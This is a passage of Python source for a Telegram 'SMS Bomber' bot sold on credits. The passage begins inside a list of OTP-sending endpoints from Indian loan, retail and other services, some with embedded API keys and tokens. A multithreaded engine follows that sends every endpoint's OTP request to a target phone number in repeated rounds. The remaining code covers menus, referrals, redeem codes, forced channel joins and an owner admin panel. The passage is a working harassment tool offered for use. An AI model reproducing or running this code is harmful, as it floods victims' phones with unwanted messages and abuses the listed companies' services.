    {"name": "Factori", "method": "POST", "url": "https://factori.com/login/check_user_exists", "headers": {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://factori.com", "referer": "https://factori.com/my-account"}, "data": "mobNumber={phone}&countryCode=91"},
    {"name": "Allen", "method": "POST", "url": "https://api.allen-live.in/api/v1/auth/sendOtp?center_id=&source=home-page-login", "headers": {"Content-Type": "application/json", "x-device-id": "9aad014a-4181-4fe7-99e1-9ac721e538b4", "x-client-type": "mweb", "origin": "https://allen.in", "referer": "https://allen.in/"}, "json": {"country_code": "91", "phone_number": "{phone}", "persona_type": "STUDENT", "otp_type": "SHARED_DEFAULT"}},
    {"name": "Rupyalelo", "method": "POST", "url": "https://apply.rupyalelo.com/api/login", "headers": {"Content-Type": "application/json", "origin": "https://apply.rupyalelo.com", "referer": "https://apply.rupyalelo.com/auth"}, "json": {"mobile": "{phone}"}},
    {"name": "ClickMyLoan", "method": "POST", "url": "https://appb.clickmyloan.com/api/v2/authentication/phone_no_verify/", "headers": {"Content-Type": "application/json", "origin": "https://web.clickmyloan.com", "referer": "https://web.clickmyloan.com/"}, "json": {"phone_number": "{phone}"}},
    {"name": "CreditSea", "method": "POST", "url": "https://backend.creditsea.com/api/v1/otp/generate-otp", "headers": {"Content-Type": "application/json", "platform": "CREDITSEA", "origin": "https://www.creditsea.com", "referer": "https://www.creditsea.com/"}, "json": {"phoneNumber": "{phone}", "isWebUser": True}},
    {"name": "NexiLoans", "method": "POST", "url": "https://api-backend.nexiloans.com/user/otp/send", "headers": {"Content-Type": "application/json", "origin": "https://apply.nexiloans.com", "referer": "https://apply.nexiloans.com/"}, "json": {"mobile": "{phone}"}},
    {"name": "Creditt", "method": "POST", "url": "https://prod-v4-app-api.credittapi.com/app/auth/mobile/otp/sent", "headers": {"Content-Type": "application/json", "appStore": "web_app", "api_version": "1.0", "appVersion": "1.0.21", "platform": "3", "origin": "https://loan.credittnow.com", "referer": "https://loan.credittnow.com/"}, "json": {"mobile": "{phone}"}},
    {"name": "UdhaarPortal", "method": "POST", "url": "https://crm.udhaarportal.com/api/Api/Website/InstantJourneyController/appCustomerRegisteration", "headers": {"Content-Type": "application/json; charset=UTF-8", "Auth": "ZTI4MTU1MzE4NWQ2MGQyZTFhNWM0NGU3M2UzMmM3MDM=", "origin": "https://www.udhaarportal.com", "referer": "https://www.udhaarportal.com/"}, "json": {"mobile": "{phone}", "event_name": "login", "utm_source": "", "utm_medium": "", "utm_campaign": "", "utm_term": "", "utm_content": ""}},
    {"name": "BlinkrLoan", "method": "POST", "url": "https://backend.blinkrloan.com/api/user/v3/send-otp", "headers": {"Content-Type": "application/json", "origin": "https://www.blinkrloan.com", "referer": "https://www.blinkrloan.com/"}, "json": {"PAN": "ABCDE1234F", "phone_number": "{phone}", "lat": "26.123456", "lng": "77.123456", "url": "https://www.blinkrloan.com/apply/pan-mobile"}},
    {"name": "SabkaLoan", "method": "POST", "url": "https://api.sabkaloan.com/api/send-otp", "headers": {"Content-Type": "application/json", "origin": "https://sabkaloan.com", "referer": "https://sabkaloan.com/"}, "json": {"mobile": "{phone}"}},
    {"name": "InCred", "method": "POST", "url": "https://gateway-api.incred.com/website-bff/public/v1/common/login/otpgenerate", "headers": {"Content-Type": "application/json", "origin": "https://www.incred.com", "referer": "https://www.incred.com/"}, "json": {"MOBILE": "{phone}", "UTM_DETAILS": {"partnerId": "9250608873861026P"}, "ON_BOARDING_TYPE": "FROM_LOAN_ENQUIRY", "STATUS": "Pending"}},
    {"name": "Sephora", "method": "POST", "url": "https://sephora.in/api/service/application/user/authentication/v1.0/login/otp?platform=6523fa5f41f4eb4c10a1d869", "headers": {"Content-Type": "application/json", "authorization": "Bearer NjUyM2ZhNWY0MWY0ZWI0YzEwYTFkODY5Ong5Z0hpYWVpZA==", "origin": "https://sephora.in", "referer": "https://sephora.in/"}, "json": {"mobile": "{phone}", "country_code": "91"}},
    {"name": "MagicPin_SMS", "method": "POST", "url": "https://webapi.magicpin.in/ultron-web/sentAuthOtp_v2/", "headers": {"Content-Type": "application/json", "auth-secret-key": "kQLMCQBrfevxhzuPpFWT", "origin": "https://magicpin.in", "referer": "https://magicpin.in/"}, "json": {"phoneNumber": "91{phone}", "authMethod": "sms", "token": ""}},
    {"name": "Oziva_SMS", "method": "POST", "url": "https://api.prod.oziva.in/nitro/send/", "headers": {"Content-Type": "application/json"}, "json": {"phone": "{phone}", "source": "order_management", "type": "sms", "consentForAddressUse": False}},
    {"name": "Codfirm_SMS", "method": "POST", "url": "https://api.codfirm.in/api/customers/login/otp/send", "headers": {"Content-Type": "application/json", "x-csrf-token": "bXk9WldL-j4gsD033RFgKkp1R7vsCBqaf6XI"}, "json": {"medium": "sms", "storeUrl": "clinikally.myshopify.com", "phone": "{phone}"}},
    {"name": "VisitApp_SMS", "method": "POST", "url": "https://api.getvisitapp.com/v3/new-auth/login-phone", "headers": {"Content-Type": "application/json"}, "json": {"phone": "{phone}", "countryCode": 91, "platform": "WEB", "ssoInfo": None, "storedUTMParams": {}, "emailCode": "", "evId": ""}},
    {"name": "RamFincorp", "method": "POST", "url": "https://loan-api.ramfincorp.com/customers/customer-login-byMobile?utm_source=Spectrum_1203M_", "headers": {"Content-Type": "application/json", "origin": "https://loan.ramfincorp.com", "referer": "https://loan.ramfincorp.com/"}, "json": {"mobile": "{phone}"}},
    {"name": "SmartCoin_SMS", "method": "POST", "url": "https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request", "headers": {"Content-Type": "application/json", "user_platform": "WEBFLOW", "platform_code": "olyv", "origin": "https://app.olyv.co.in"}, "json": {"phone_number": "{phone}", "app_version": "100101", "channel": "SMS", "request_type": "REGISTRATION", "onboarding_consent": True}},
    {"name": "IGP_SMS", "method": "POST", "url": "https://www.igp.com/v2/loginSignup", "headers": {"Content-Type": "application/json; charset=UTF-8"}, "json": {"email": "", "mprefix": "91", "mob": "{phone}", "cid": "99", "claimNumber": False, "newUserFlag": False, "verifyOtp": False, "otp": "", "isGuest": False, "isInternational": False}},
    {"name": "Licious", "method": "POST", "url": "https://www.licious.com/auth/api/v1/sendOtp", "headers": {"Content-Type": "application/json", "origin": "https://www.licious.com", "referer": "https://www.licious.com/"}, "json": {"mobile": "{phone}", "countryCode": "+91"}},
    {"name": "Happi_SMS", "method": "POST", "url": "https://dev-services.happimobiles.com/api/user-login/homepage", "headers": {"Content-Type": "application/json"}, "json": {"mobile": "{phone}"}},
]

NUM_APIS = len(BOMBER_APIS)


# ==================== BOMBER ENGINE ====================
def fire_one(api, phone):
    try:
        url = api["url"].replace("{phone}", phone)
        method = api.get("method", "POST")
        headers = {**HEADERS, **api.get("headers", {})}
        if method == "GET":
            r = API_HTTP.get(url, headers=headers, timeout=5, verify=False)
        elif "json" in api:
            payload = json.loads(json.dumps(api["json"]).replace("{phone}", phone))
            r = API_HTTP.post(url, headers=headers, json=payload, timeout=5, verify=False)
        else:
            payload = api.get("data", "").replace("{phone}", phone)
            r = API_HTTP.post(url, headers=headers, data=payload, timeout=5, verify=False)
        return 200 <= r.status_code < 300
    except Exception:
        return False


def run_bomber(chat_id, uid, phone, quantity, progress_msg_id, state_obj):
    stop_ev = state_obj["stop"]
    total_planned = NUM_APIS * quantity
    sent = 0
    success = 0
    fail = 0
    rounds_done = 0
    start_t = time.time()
    is_free = is_admin(uid) or is_premium(uid)
    if not is_free:
        adjust_credits(uid, -quantity)

    def update_progress(round_no, elapsed):
        pct = int((sent / total_planned) * 100) if total_planned else 0
        bar = progress_bar(pct, 100, 10)
        try:
            edit_ui(chat_id, progress_msg_id, (
                f"💣 <b>{sc('BOMBING IN PROGRESS')}</b>\n"
                f"{DIVIDER}\n"
                f"📱 <b>Target:</b> <code>{phone}</code>\n"
                f"🔢 <b>Round:</b> {round_no}/{quantity}\n"
                f"📊 {bar}\n"
                f"✅ <b>Success:</b> {success}\n"
                f"❌ <b>Failed:</b> {fail}\n"
                f"⏱️ <b>Elapsed:</b> {elapsed}s\n"
                f"{DIVIDER}\n"
                f"{powered_by_line()}"
            ), reply_markup=stop_bomb_kb())
        except Exception:
            pass

    try:
        for round_no in range(1, quantity + 1):
            if stop_ev.is_set():
                break
            futures = []
            with ThreadPoolExecutor(max_workers=20) as ex:
                for api in BOMBER_APIS:
                    if stop_ev.is_set():
                        break
                    futures.append(ex.submit(fire_one, api, phone))
                for f in futures:
                    if stop_ev.is_set():
                        f.cancel()
                        continue
                    try:
                        ok = f.result(timeout=6)
                    except Exception:
                        ok = False
                    sent += 1
                    if ok:
                        success += 1
                    else:
                        fail += 1
            rounds_done = round_no
            elapsed = round(time.time() - start_t, 1)
            update_progress(round_no, elapsed)
            if round_no < quantity and not stop_ev.is_set():
                time.sleep(0.3)

        if not is_free:
            refund = quantity - rounds_done
            if refund > 0:
                adjust_credits(uid, refund)

        increment_bombs_count(uid, rounds_done)

        elapsed = round(time.time() - start_t, 1)
        stopped = stop_ev.is_set() and rounds_done < quantity
        title = "BOMBING STOPPED ⚠️" if stopped else "BOMBING COMPLETE ✅"
        charged = rounds_done
        final = format_modern_msg(title, f"<i>{'Stopped early' if stopped else 'Attack finished'} in {elapsed}s</i>", [
            f"📱 <b>Target:</b> <code>{phone}</code>",
            f"🔢 <b>Rounds:</b> {rounds_done}/{quantity}",
            f"📤 <b>Total Sent:</b> <code>{sent}</code>",
            f"✅ <b>Success:</b> <code>{success}</code>",
            f"❌ <b>Failed:</b> <code>{fail}</code>",
            f"🪙 <b>Credits Charged:</b> <code>{charged}</code>" + (" (FREE)" if is_free else ""),
            f"💰 <b>New Balance:</b> <code>{get_credits(uid)}</code>",
        ], use_quote=True)
        try:
            edit_ui(chat_id, progress_msg_id, final, reply_markup=main_menu_kb(uid))
            trigger_reaction_4s(chat_id, progress_msg_id, "🎉" if not stopped else "😢")
        except Exception:
            safe_send_message(chat_id, final, reply_markup=main_menu_kb(uid))
    except Exception as e:
        print(f"[BOMBER ERR] {e}")
    finally:
        BOMBER_ACTIVE.pop(chat_id, None)


# ==================== KEYBOARDS ====================
def main_menu_kb(uid=None):
    t_bomb = cfg_btn_theme("bomber") or "danger"
    t_util = cfg_btn_theme("utility") or "danger"
    t_links = cfg_btn_theme("links") or "primary"
    kb = InlineKeyboardMarkup()
    kb.row(make_btn("💣  SMS Bomber", style=t_bomb, callback_data="menu_bomber"))
    kb.row(
        make_btn("💜  Refer & Earn", style=t_util, callback_data="menu_refer"),
        make_btn("🎟  Redeem Code", style=t_util, callback_data="menu_redeem"),
    )
    kb.row(make_btn("💎  My Wallet", style=t_util, callback_data="menu_wallet"))
    kb.row(
        make_btn("👑  Owner", style=t_links, url=cfg_owner_link()),
        make_btn("📢  Channel", style=t_links, url=cfg_channel_link()),
    )
    if uid and is_owner(uid):
        kb.row(make_btn("⚙️  Admin Panel (Owner)", style="danger", callback_data="adm_panel_1"))
    return kb


def cancel_kb():
    return InlineKeyboardMarkup(inline_keyboard=[[
        make_btn("❌  Cancel", style="danger", callback_data="act_cancel"),
        make_btn("🏠  Main Menu", style="primary", callback_data="act_main_menu")
    ]])


def stop_bomb_kb():
    return InlineKeyboardMarkup(inline_keyboard=[[
        make_btn("🛑  STOP BOMBING", style="danger", callback_data="bomb_stop")
    ]])


# ==================== DASHBOARD ====================
def home_text(user, is_new=False):
    uid = user.id
    u = get_user(uid) or {}
    credits = int(u.get("credits", 0))
    bombs = int(u.get("bombs_used", 0))
    refs = int(u.get("referrals", 0))
    prem = is_premium(uid)
    prem_tag = "💎 Premium" if prem else "🆓 Free"
    welcome = f"\n🎁 <b>Welcome Bonus: +{cfg_welcome_bonus()} Credits!</b>" if is_new else ""
    return (
        f"<b>💣  {html.escape(cfg_bot_name().upper())}  💣</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        "<i>Ultra-Fast SMS Bomber</i>\n"
        "<i>Multi-API Engine · Instant Fire</i>\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"👤  <b>User:</b>  {html.escape(user.first_name or 'Guest')}\n"
        f"🆔  <b>ID:</b>  <code>{uid}</code>\n"
        f"💎  <b>Status:</b>  {prem_tag}\n"
        f"💣  <b>Bombs Used:</b>  {bombs}\n"
        f"👥  <b>Referrals:</b>  {refs}\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"💰  <b>Credits:</b>  <b>{credits}</b>{welcome}\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        f"{owner_footer_line()}\n"
        "👇  <i>Choose an option below</i>\n\n"
        f"{powered_by_line()}"
    )


def stream_dashboard(chat_id, user, edit_msg_id=None, is_media=False, is_new=False):
    txt = home_text(user, is_new)
    kb = main_menu_kb(user.id)
    if edit_msg_id:
        safe_edit_or_send(chat_id, edit_msg_id, txt, reply_markup=kb, is_media=is_media)
        return
    bot_name = cfg_bot_name()
    draft_id = secrets.randbelow(2_000_000_000) + 1
    for frame, delay in [(f"Opening {bot_name}...", 0.35), ("STARTING...", 0.25), (f"Opening {bot_name}...", 0.35), ("STARTING...", 0.25)]:
        if send_draft(chat_id, draft_id, frame):
            time.sleep(delay)
        else:
            break
    sent = safe_send_message(chat_id, txt, reply_markup=kb)
    if sent:
        trigger_reaction_4s(chat_id, sent.message_id, "⚡")


def send_force_join_prompt(chat_id, animate=True):
    channels = get_force_joins()
    ch_lines = [f"{i}. <b>{html.escape(ch['title'])}</b>" for i, ch in enumerate(channels, 1)]
    kb = InlineKeyboardMarkup()
    for i in range(0, len(channels), 2):
        row = []
        for ch in channels[i:i+2]:
            row.append(make_btn(f"📢 {ch['title']}", style="primary", url=ch["link"]))
        kb.row(*row)
    kb.row(make_btn("✅  I Joined — Verify", style="success", callback_data="check_subscription"))
    txt = format_modern_msg("FORCE JOIN REQUIRED", "\n".join(ch_lines), [
        "<i>Join all channels to unlock bot access.</i>",
        "<blockquote>⚡ <b>JOIN → VERIFY → UNLOCK</b></blockquote>",
    ])
    sent = safe_send_message(chat_id, txt, reply_markup=kb)
    if sent:
        trigger_reaction_4s(chat_id, sent.message_id, "🔒")


# ==================== /START ====================
@bot.message_handler(commands=["start"])
def start_command(message):
    if message.chat.type == "channel":
        return
    chat_id = message.chat.id
    user = message.from_user
    uid = user.id
    if message.chat.type in ("group", "supergroup"):
        if not is_group_allowed(chat_id):
            return
    pop_state(chat_id)
    trigger_ghost_reaction_first(chat_id, message.message_id)
    is_new = register_or_update_user(uid, user.username, user.first_name)
    parts = (message.text or "").split(maxsplit=1)
    if len(parts) > 1 and parts[1].strip().startswith("ref_"):
        ref_raw = parts[1].strip().replace("ref_", "", 1)
        if ref_raw.isdigit():
            save_pending_referrer_if_brand_new(uid, int(ref_raw), is_new)
    if message.chat.type == "private":
        try:
            rm = bot.send_message(chat_id, "⚡", reply_markup=ReplyKeyboardRemove())
            bot.delete_message(chat_id, rm.message_id)
        except:
            pass
        if not check_all_force_joins(uid):
            send_force_join_prompt(chat_id, animate=True)
            return
    process_referral_reward(uid)
    stream_dashboard(chat_id, user, is_new=is_new)


# ==================== CALLBACKS ====================
@bot.callback_query_handler(func=lambda call: True)
def handle_all_callbacks(call):
    user = call.from_user
    uid = user.id
    chat_id = call.message.chat.id
    msg_id = call.message.message_id
    if call.message.chat.type in ("group", "supergroup"):
        if not is_group_allowed(chat_id):
            fast_answer_cb(call.id, "🚫 Group not allowed", show_alert=True)
            return
    is_media = bool(getattr(call.message, "video", None) or getattr(call.message, "photo", None) or getattr(call.message, "animation", None))
    data = call.data or ""
    register_or_update_user(uid, user.username, user.first_name)

    if data == "check_subscription":
        JOIN_CACHE.pop(uid, None)
        if check_all_force_joins(uid):
            fast_answer_cb(call.id, "✅ Verified!")
            try:
                bot.delete_message(chat_id, msg_id)
            except:
                pass
            process_referral_reward(uid)
            stream_dashboard(chat_id, user)
        else:
            fast_answer_cb(call.id, "❌ Join all channels!", show_alert=True)
        return

    if call.message.chat.type == "private" and not check_all_force_joins(uid):
        fast_answer_cb(call.id, "🔒 Join required!", show_alert=True)
        send_force_join_prompt(chat_id, animate=False)
        return
    process_referral_reward(uid)

    if data in ("act_main_menu", "act_cancel"):
        pop_state(chat_id)
        BOMBER_TEMP.pop(chat_id, None)
        fast_answer_cb(call.id, "🏠 Main Menu")
        stream_dashboard(chat_id, user, edit_msg_id=msg_id, is_media=is_media)
        return

    if data == "menu_bomber":
        if chat_id in BOMBER_ACTIVE:
            fast_answer_cb(call.id, "⚠️ Already bombing! Wait or STOP.", show_alert=True)
            return
        fast_answer_cb(call.id, "🎯 Target Number")
        set_state(chat_id, "STATE_BOMB_NUM")
        box = format_modern_msg("TARGET NUMBER", "", [
            "📱 <b>Enter 10-digit mobile number</b>",
            "💡 <b>Example:</b> <code>9999999999</code>",
            "━━━━━━━━━━━━━━━━━━━━",
            f"💰 <b>Your Credits:</b>  <code>{get_credits(uid)}</code>",
        ], "SEND TARGET IN CHAT NOW", use_quote=True)
        safe_edit_or_send(chat_id, msg_id, box, reply_markup=cancel_kb(), is_media=is_media)
        return

    if data == "bomb_stop":
        st = BOMBER_ACTIVE.get(chat_id)
        if st:
            st["stop"].set()
            fast_answer_cb(call.id, "🛑 Stopping...", show_alert=True)
            try:
                edit_ui(chat_id, msg_id, "🛑 <b>STOPPING BOMBING...</b>\n\n<i>Please wait...</i>")
            except:
                pass
        else:
            fast_answer_cb(call.id, "No active bombing", show_alert=True)
        return

    if data == "menu_refer":
        pop_state(chat_id)
        fast_answer_cb(call.id, "💜 Refer & Earn")
        u = get_user(uid) or {}
        refs = int(u.get("referrals", 0))
        ref_link = get_referral_link(uid)
        reward = cfg_refer_bonus()
        share_url = f"https://t.me/share/url?url={urllib.parse.quote(f'💣 {cfg_bot_name()} — Join: {ref_link}')}"
        box = format_modern_msg("REFER & EARN", f"<b>Your Invite Link:</b>\n<code>{html.escape(ref_link)}</code>", [
            f"🎁 <b>Reward:</b>  +{reward} Credits per verified user",
            f"👥 <b>Total Refs:</b>  {refs}/10",
            f"📈 {progress_bar(refs, 10)}",
            f"💰 <b>Balance:</b>  <b>{get_credits(uid)} Credits</b>",
        ], use_quote=True)
        kb = InlineKeyboardMarkup()
        kb.row(make_btn("📤  Share Link", style="success", url=share_url),
               make_btn("📋  Copy Link", style="success", copy_text=ref_link))
        kb.row(make_btn("🏠  Main Menu", style="primary", callback_data="act_main_menu"))
        safe_edit_or_send(chat_id, msg_id, box, reply_markup=kb, is_media=is_media)
        return

    if data == "menu_redeem":
        set_state(chat_id, "STATE_REDEEM")
        fast_answer_cb(call.id, "🎟 Redeem Code")
        box = format_modern_msg("REDEEM CODE", "<i>Send your redeem code below</i>", [
            "💡 <b>Example:</b>  <code>VOLGA+AB12CD34</code>",
        ], use_quote=True)
        safe_edit_or_send(chat_id, msg_id, box, reply_markup=cancel_kb(), is_media=is_media)
        return

    if data == "menu_wallet":
        pop_state(chat_id)
        fast_answer_cb(call.id, "💎 My Wallet")
        u = get_user(uid) or {}
        box = format_modern_msg("MY WALLET", "", [
            f"💰 <b>Credits:</b>  <b>{get_credits(uid)}</b>",
            f"🔰 <b>Plan:</b>  {html.escape(get_premium_label(uid))}",
            f"💣 <b>Bombs Used:</b>  {int(u.get('bombs_used', 0))}",
            f"👥 <b>Referrals:</b>  {int(u.get('referrals', 0))}",
        ], use_quote=True)
        kb = InlineKeyboardMarkup()
        kb.row(make_btn("💜  Refer", style="danger", callback_data="menu_refer"),
               make_btn("🎟  Redeem", style="danger", callback_data="menu_redeem"))
        kb.row(make_btn("🏠  Main Menu", style="primary", callback_data="act_main_menu"))
        safe_edit_or_send(chat_id, msg_id, box, reply_markup=kb, is_media=is_media)
        return

    if data.startswith("adm_"):
        if not is_owner(uid):
            fast_answer_cb(call.id, "❌ Owner Only", show_alert=True)
            return
        if data == "adm_panel_1":
            pop_state(chat_id)
            fast_answer_cb(call.id, "⚙️ Admin (1/2)")
            box = format_modern_msg("OWNER PANEL (1/2)", "<i>Stats, Users, Premium, Credits</i>", [owner_footer_line()])
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_panel_kb(1), is_media=is_media)
            return
        if data == "adm_panel_2":
            pop_state(chat_id)
            fast_answer_cb(call.id, "⚙️ Admin (2/2)")
            box = format_modern_msg("OWNER PANEL (2/2)", "<i>Admins, Force Join</i>", [owner_footer_line()])
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_panel_kb(2), is_media=is_media)
            return
        if data == "adm_stats":
            safe_edit_or_send(chat_id, msg_id, build_stats_box(), reply_markup=get_admin_back_kb(1), is_media=is_media)
            return
        if data == "adm_users":
            safe_edit_or_send(chat_id, msg_id, build_users_list_box(), reply_markup=get_admin_back_kb(1), is_media=is_media)
            return
        if data == "adm_prem_list":
            safe_edit_or_send(chat_id, msg_id, build_premium_list_box(), reply_markup=get_admin_back_kb(1), is_media=is_media)
            return
        if data == "adm_list_redeem":
            safe_edit_or_send(chat_id, msg_id, build_active_redeems_box(), reply_markup=get_admin_back_kb(1), is_media=is_media)
            return
        if data == "adm_all_fj":
            safe_edit_or_send(chat_id, msg_id, build_fj_list_box(), reply_markup=get_admin_back_kb(2), is_media=is_media)
            return

        if data == "adm_set_prem":
            set_state(chat_id, "ADM_SET_PREM")
            fast_answer_cb(call.id, "💎 Give Premium")
            box = format_modern_msg("GIVE PREMIUM", "", ["✍️ Send: <code>USER_ID DAYS</code>", "💡 Use <code>0</code> for Lifetime"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(1), is_media=is_media)
            return
        if data == "adm_rem_prem":
            set_state(chat_id, "ADM_REM_PREM")
            fast_answer_cb(call.id, "🚫 Remove Premium")
            box = format_modern_msg("REMOVE PREMIUM", "", ["✍️ Send numeric <code>USER_ID</code>"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(1), is_media=is_media)
            return
        if data == "adm_add_credit":
            set_state(chat_id, "ADM_ADD_CREDIT")
            fast_answer_cb(call.id, "🪙 Add Credits")
            box = format_modern_msg("ADD CREDITS", "", ["✍️ Send: <code>USER_ID AMOUNT</code>"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(1), is_media=is_media)
            return
        if data == "adm_deduct_credit":
            set_state(chat_id, "ADM_DEDUCT_CREDIT")
            fast_answer_cb(call.id, "💸 Deduct Credits")
            box = format_modern_msg("DEDUCT CREDITS", "", ["✍️ Send: <code>USER_ID AMOUNT</code>"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(1), is_media=is_media)
            return
        if data == "adm_gen_redeem":
            set_state(chat_id, "ADM_GEN_REDEEM")
            fast_answer_cb(call.id, "🎁 Generate Redeem")
            box = format_modern_msg("GENERATE REDEEM", "", ["✍️ Send: <code>CREDITS USES</code>", "💡 Example: <code>500 10</code>"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(1), is_media=is_media)
            return
        if data == "adm_broadcast":
            set_state(chat_id, "ADM_BROADCAST")
            fast_answer_cb(call.id, "📢 Broadcast")
            box = format_modern_msg("BROADCAST", "", ["✍️ Send message to broadcast to all users"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(1), is_media=is_media)
            return
        if data == "adm_add_admin":
            set_state(chat_id, "ADM_ADD_ADMIN")
            fast_answer_cb(call.id, "➕ Add Admin")
            box = format_modern_msg("ADD ADMIN", "", ["✍️ Send numeric <code>USER_ID</code>"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(2), is_media=is_media)
            return
        if data == "adm_rem_admin":
            set_state(chat_id, "ADM_REM_ADMIN")
            fast_answer_cb(call.id, "➖ Remove Admin")
            admins_txt = ", ".join(f"<code>{a}</code>" for a in cfg_admin_ids())
            box = format_modern_msg("REMOVE ADMIN", "", [f"👑 Admins: {admins_txt}", "✍️ Send numeric <code>USER_ID</code>"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(2), is_media=is_media)
            return
        if data == "adm_set_fj":
            set_state(chat_id, "ADM_SET_FJ")
            fast_answer_cb(call.id, "📢 Add Force Join")
            box = format_modern_msg("ADD FORCE JOIN", "", ["✍️ Send: <code>CHANNEL_ID LINK TITLE</code>"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(2), is_media=is_media)
            return
        if data == "adm_del_fj":
            rows = get_force_joins()
            if not rows:
                fast_answer_cb(call.id, "❌ No Force Join!", show_alert=True)
                return
            set_state(chat_id, "ADM_DEL_FJ")
            lines = [f"{i}. <b>{html.escape(r['title'])}</b>" for i, r in enumerate(rows, 1)]
            box = format_modern_msg("DELETE FORCE JOIN", "", lines + ["", "✍️ Send number or <code>all</code>"], use_quote=True)
            safe_edit_or_send(chat_id, msg_id, box, reply_markup=get_admin_cancel_kb(2), is_media=is_media)
            return

    fast_answer_cb(call.id)


# ==================== ADMIN VIEWS ====================
def get_admin_panel_kb(page=1):
    kb = InlineKeyboardMarkup()
    if page == 2:
        kb.row(make_btn("➕ Add Admin", style="success", callback_data="adm_add_admin"),
               make_btn("➖ Remove Admin", style="danger", callback_data="adm_rem_admin"))
        kb.row(make_btn("📢 Add Force Join", style="success", callback_data="adm_set_fj"),
               make_btn("🗑 Delete Force Join", style="danger", callback_data="adm_del_fj"))
        kb.row(make_btn("📋 Force Join List", style="primary", callback_data="adm_all_fj"))
        kb.row(make_btn("« Page 1", style="primary", callback_data="adm_panel_1"),
               make_btn("🏠 Main Menu", style="primary", callback_data="act_main_menu"))
        return kb
    kb.row(make_btn("📊 Bot Stats", style="primary", callback_data="adm_stats"),
           make_btn("👥 Users List", style="primary", callback_data="adm_users"))
    kb.row(make_btn("💎 Give Premium", style="success", callback_data="adm_set_prem"),
           make_btn("🚫 Remove Premium", style="danger", callback_data="adm_rem_prem"))
    kb.row(make_btn("👑 Premium List", style="primary", callback_data="adm_prem_list"),
           make_btn("🎟 Active Redeems", style="primary", callback_data="adm_list_redeem"))
    kb.row(make_btn("🪙 Add Credits", style="success", callback_data="adm_add_credit"),
           make_btn("💸 Deduct Credits", style="danger", callback_data="adm_deduct_credit"))
    kb.row(make_btn("🎁 Generate Redeem", style="success", callback_data="adm_gen_redeem"),
           make_btn("📢 Broadcast", style="primary", callback_data="adm_broadcast"))
    kb.row(make_btn("Page 2 »", style="primary", callback_data="adm_panel_2"),
           make_btn("🏠 Main Menu", style="primary", callback_data="act_main_menu"))
    return kb


def get_admin_back_kb(page=1):
    return InlineKeyboardMarkup(inline_keyboard=[[
        make_btn("⚙️ Back to Admin", style="primary", callback_data=f"adm_panel_{page}"),
        make_btn("🏠 Main Menu", style="primary", callback_data="act_main_menu")
    ]])


def get_admin_cancel_kb(page=1):
    return InlineKeyboardMarkup(inline_keyboard=[[
        make_btn("❌ Cancel", style="danger", callback_data=f"adm_panel_{page}"),
        make_btn("🏠 Main Menu", style="primary", callback_data="act_main_menu")
    ]])


def build_stats_box():
    with DB_LOCK:
        conn = get_db_conn()
        c = conn.cursor()
        c.execute("SELECT COUNT(*) FROM users"); total_u = c.fetchone()[0]
        c.execute("SELECT COALESCE(SUM(credits), 0) FROM users"); total_cr = c.fetchone()[0]
        c.execute("SELECT COALESCE(SUM(bombs_used), 0) FROM users"); total_bombs = c.fetchone()[0]
        c.execute("SELECT COALESCE(SUM(referrals), 0) FROM users"); total_refs = c.fetchone()[0]
        c.execute("SELECT COUNT(*) FROM redeem_codes WHERE uses_left > 0"); active_codes = c.fetchone()[0]
        conn.close()
    prem_cnt = len(list_premium_users())
    fj_cnt = len(get_force_joins())
    return format_modern_msg("BOT STATISTICS", f"<i>{html.escape(cfg_bot_name())}</i>", [
        f"👥 <b>Total Users:</b>  <code>{total_u}</code>",
        f"💎 <b>Premium Users:</b>  <code>{prem_cnt}</code>",
        f"💣 <b>Total Bombs:</b>  <code>{total_bombs}</code>",
        f"🪙 <b>Total Credits:</b>  <code>{total_cr}</code>",
        f"🤝 <b>Total Refs:</b>  <code>{total_refs}</code>",
        f"🎟 <b>Active Codes:</b>  <code>{active_codes}</code>",
        f"📢 <b>Force Joins:</b>  <code>{fj_cnt}</code>",
        f"👑 <b>Admins:</b>  <code>{len(cfg_admin_ids())}</code>",
        "━━━━━━━━━━━━━━━━━━━━",
        f"💣 <b>Active APIs:</b>  <code>{NUM_APIS}</code>",
        f"📊 <b>Allowed Groups:</b>  <code>{len(cfg_allowed_groups())}</code>",
    ], use_quote=True)


def build_users_list_box():
    with DB_LOCK:
        conn = get_db_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT COUNT(*) FROM users"); total = c.fetchone()[0]
        c.execute("SELECT * FROM users ORDER BY joined_at DESC LIMIT 40")
        rows = [dict(r) for r in c.fetchall()]
        conn.close()
    lines = [f"👥 <b>Total Users:</b>  <code>{total}</code>\n"]
    if not rows:
        lines.append("❌ No users yet.")
    else:
        for idx, u in enumerate(rows, 1):
            uname = f"@{html.escape(u['username'])}" if u.get("username") else "NoUsername"
            vip = " 💎" if (float(u.get("premium_expiry") or 0) == -1 or float(u.get("premium_expiry") or 0) > time.time()) else ""
            lines.append(f"{idx}. <code>{u['user_id']}</code> ({uname}) — <b>{u['credits']}c</b>{vip}")
    return format_modern_msg("USERS LIST (LATEST 40)", "", lines, use_quote=True)


def build_premium_list_box():
    rows = list_premium_users()
    if not rows:
        return format_modern_msg("PREMIUM USERS", "", ["❌ No active premium users."], use_quote=True)
    lines = []
    for idx, u in enumerate(rows, 1):
        uname = f"@{html.escape(u['username'])}" if u.get("username") else "NoUsername"
        exp = float(u.get("premium_expiry") or 0)
